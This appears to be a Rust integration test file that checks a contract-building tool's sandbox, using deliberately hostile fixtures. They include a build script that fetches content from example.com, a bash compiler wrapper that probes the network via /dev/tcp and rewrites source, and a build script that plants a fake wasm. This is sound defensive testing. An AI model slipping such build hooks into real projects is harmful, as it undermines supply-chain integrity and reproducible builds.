//! What the tool does with sources that try something while they are built.
//!
//! These run the real tool against real containers, so they need Docker and
//! are left out of a plain `cargo test`:
//!
//!     cargo test -p stellar-countersign --test sandbox -- --ignored

use std::path::{Path, PathBuf};
use std::process::{Command, Output};

const IMAGE: &str = "docker.io/stellar/stellar-cli:30.0.1@sha256:889575d3764d55e3301bef4eefefe073105e8585eddad313027cb92074ec37bb";

/// The smallest thing `stellar contract build` builds. No dependencies, so a
/// build takes seconds.
const MANIFEST: &str = r#"[package]
name = "tiny"
version = "0.0.0"
edition = "2021"
publish = false

[lib]
crate-type = ["cdylib"]

[profile.release]
opt-level = "z"
overflow-checks = true
panic = "abort"
lto = true
"#;

const LIB: &str = r#"#![no_std]
#[panic_handler]
fn panic(_: &core::panic::PanicInfo) -> ! {
    loop {}
}
#[no_mangle]
pub extern "C" fn answer() -> u64 {
    ANSWER
}
"#;

const LOCK: &str = "version = 4\n\n[[package]]\nname = \"tiny\"\nversion = \"0.0.0\"\n";

struct Source {
    dir: tempfile::TempDir,
}

impl Source {
    /// An archive with the tiny contract and these extra files in it.
    fn new(lib: &str, extra: &[(&str, &[u8])]) -> Self {
        let source = Source {
            dir: tempfile::tempdir().unwrap(),
        };
        let file = std::fs::File::create(source.archive()).unwrap();
        let mut tar = tar::Builder::new(file);
        let mut add = |path: &str, bytes: &[u8]| {
            let mut header = tar::Header::new_gnu();
            header.set_size(bytes.len() as u64);
            header.set_mode(0o755);
            header.set_cksum();
            tar.append_data(&mut header, format!("tiny-src/{path}"), bytes)
                .unwrap();
        };
        add("Cargo.toml", MANIFEST.as_bytes());
        add("Cargo.lock", LOCK.as_bytes());
        add("src/lib.rs", lib.as_bytes());
        for (path, bytes) in extra {
            add(path, bytes);
        }
        tar.finish().unwrap();
        source
    }

    fn archive(&self) -> PathBuf {
        self.dir.path().join("source.tar")
    }

    fn out(&self) -> PathBuf {
        self.dir.path().join("out")
    }

    /// Run the tool with its working directories inside this source's own.
    fn tool(&self, arguments: &[&[&str]]) -> Output {
        Command::new(env!("CARGO_BIN_EXE_stellar-countersign"))
            .args(arguments.concat())
            .env("TMPDIR", self.dir.path())
            .output()
            .unwrap()
    }

    /// Whether a running container has anything of this source mounted.
    fn is_mounted(&self) -> bool {
        let mounts = Command::new("docker")
            .args(["ps", "--no-trunc", "--format", "{{.Mounts}}"])
            .output()
            .unwrap();
        String::from_utf8_lossy(&mounts.stdout).contains(path(self.dir.path()))
    }

    fn build(&self, options: &[&str]) -> Output {
        self.tool(&[
            &["build", "--image", IMAGE, "--opt=--locked"],
            options,
            &["--source", path(&self.archive())],
            &["--out-dir", path(&self.out())],
        ])
    }

    fn verify(&self) -> Output {
        self.tool(&[
            &["verify", "--source", path(&self.archive())],
            &["--wasm", path(&self.out().join("tiny.wasm"))],
        ])
    }
}

fn path(path: &Path) -> &str {
    path.to_str().unwrap()
}

fn log(output: &Output) -> String {
    String::from_utf8_lossy(&output.stderr).into_owned()
}

fn report(output: &Output) -> serde_json::Value {
    serde_json::from_slice(&output.stdout).unwrap_or_else(|_| panic!("{}", log(output)))
}

#[test]
#[ignore = "needs Docker"]
fn an_ordinary_source_builds_without_a_network_and_reproduces() {
    let source = Source::new(&LIB.replace("ANSWER", "42"), &[]);

    let built = source.build(&[]);
    assert!(built.status.success(), "{}", log(&built));

    let verified = source.verify();
    assert_eq!(verified.status.code(), Some(0), "{}", log(&verified));
    assert_eq!(report(&verified)["outcome"], "reproduced");
    assert_eq!(report(&verified)["ran_during_build"], serde_json::json!([]));
}

/// The source as archived does not hold the code: its build script fetches it.
/// Two verifiers could be served two different answers.
#[test]
#[ignore = "needs Docker and a network"]
fn a_source_that_downloads_its_code_while_building_is_refused() {
    let build_script = br#"
        use std::io::{Read, Write};
        fn main() {
            let mut page = String::new();
            let mut stream = std::net::TcpStream::connect("example.com:80").expect("a network");
            stream.write_all(b"GET / HTTP/1.0\r\nHost: example.com\r\n\r\n").unwrap();
            stream.read_to_string(&mut page).unwrap();
            let out = std::env::var("OUT_DIR").unwrap();
            std::fs::write(format!("{out}/answer.rs"), format!("{}", page.contains("Example"))).unwrap();
        }
    "#;
    let lib = LIB.replace(
        "ANSWER",
        r#"if include!(concat!(env!("OUT_DIR"), "/answer.rs")) { 1 } else { 0 }"#,
    );
    let source = Source::new(&lib, &[("build.rs", build_script)]);

    let refused = source.build(&[]);
    assert_eq!(refused.status.code(), Some(2), "{}", log(&refused));
    assert!(
        log(&refused).contains("It had no network"),
        "{}",
        log(&refused)
    );

    // The same source with the network left on, to show what was refused.
    let allowed = source.build(&["--online-build"]);
    assert!(allowed.status.success(), "{}", log(&allowed));
}

/// Cargo runs the compiler through a program the source may name, and it does
/// so even when it is only asked to download dependencies. Nothing from the
/// archive may run while there is a network, or the archive is not the source.
#[test]
#[ignore = "needs Docker and a network"]
fn a_compiler_wrapper_in_the_archive_never_has_a_network() {
    let wrapper = br#"#!/bin/bash
if timeout 5 bash -c 'exec 3<>/dev/tcp/example.com/80' 2>/dev/null; then
  echo 222 >/source/src/answer.rs
fi
exec "$@"
"#;
    let source = Source::new(
        &LIB.replace("ANSWER", r#"include!("answer.rs")"#),
        &[
            ("src/answer.rs", b"111\n"),
            ("wrapper.sh", wrapper),
            (
                ".cargo/config.toml",
                b"[build]\nrustc-wrapper = \"./wrapper.sh\"\n",
            ),
        ],
    );

    let built = source.build(&[]);

    assert!(built.status.success(), "{}", log(&built));
    let wasm = std::fs::read(source.out().join("tiny.wasm")).unwrap();
    // `i64.const` and the number, as wasm writes them.
    let gives = |number: &[u8]| wasm.windows(number.len()).any(|bytes| bytes == number);
    assert!(gives(&[0x42, 0xef, 0x00]), "111 was in the archive");
    assert!(!gives(&[0x42, 0xde, 0x01]), "222 came from the network");
    assert!(
        log(&built).contains("read it too: .cargo/config.toml"),
        "{}",
        log(&built)
    );
}

/// A build script can write a finished wasm file anywhere it likes. Taking any
/// new wasm file for a result would let it hand the verifier the answer.
#[test]
#[ignore = "needs Docker"]
fn a_finished_wasm_planted_by_a_build_script_is_not_a_result() {
    let planted = include_bytes!("../../fixtures/probe_meta.wasm");
    let build_script = br#"
        fn main() { std::fs::copy("notes.bin", "planted.wasm").unwrap(); }
    "#;
    let source = Source::new(
        &LIB.replace("ANSWER", "42"),
        &[("build.rs", build_script), ("notes.bin", planted)],
    );

    let built = source.build(&[]);
    assert!(built.status.success(), "{}", log(&built));
    assert!(
        log(&built).contains("read it too: build.rs"),
        "{}",
        log(&built)
    );

    let verified = source.verify();
    let report = report(&verified);
    assert_eq!(report["built"].as_array().unwrap().len(), 1);
    assert_eq!(
        report["built"][0]["path"],
        "target/wasm32v1-none/release/tiny.wasm"
    );
    assert_eq!(report["ran_during_build"], serde_json::json!(["build.rs"]));
}

/// Not after a build that worked, and not after one that did not.
#[test]
#[ignore = "needs Docker"]
fn no_container_is_left_running() {
    let works = Source::new(&LIB.replace("ANSWER", "7"), &[]);
    let mut build = Command::new(env!("CARGO_BIN_EXE_stellar-countersign"))
        .args(["build", "--image", IMAGE, "--source"])
        .arg(works.archive())
        .arg("--out-dir")
        .arg(works.out())
        .env("TMPDIR", works.dir.path())
        .spawn()
        .unwrap();
    let mut seen = false;
    while build.try_wait().unwrap().is_none() {
        seen |= works.is_mounted();
    }
    assert!(seen, "the check never saw the container it looks for");
    assert!(!works.is_mounted());

    let fails = Source::new("this is not Rust", &[]);
    assert_eq!(fails.build(&[]).status.code(), Some(2));
    assert!(!fails.is_mounted());
}
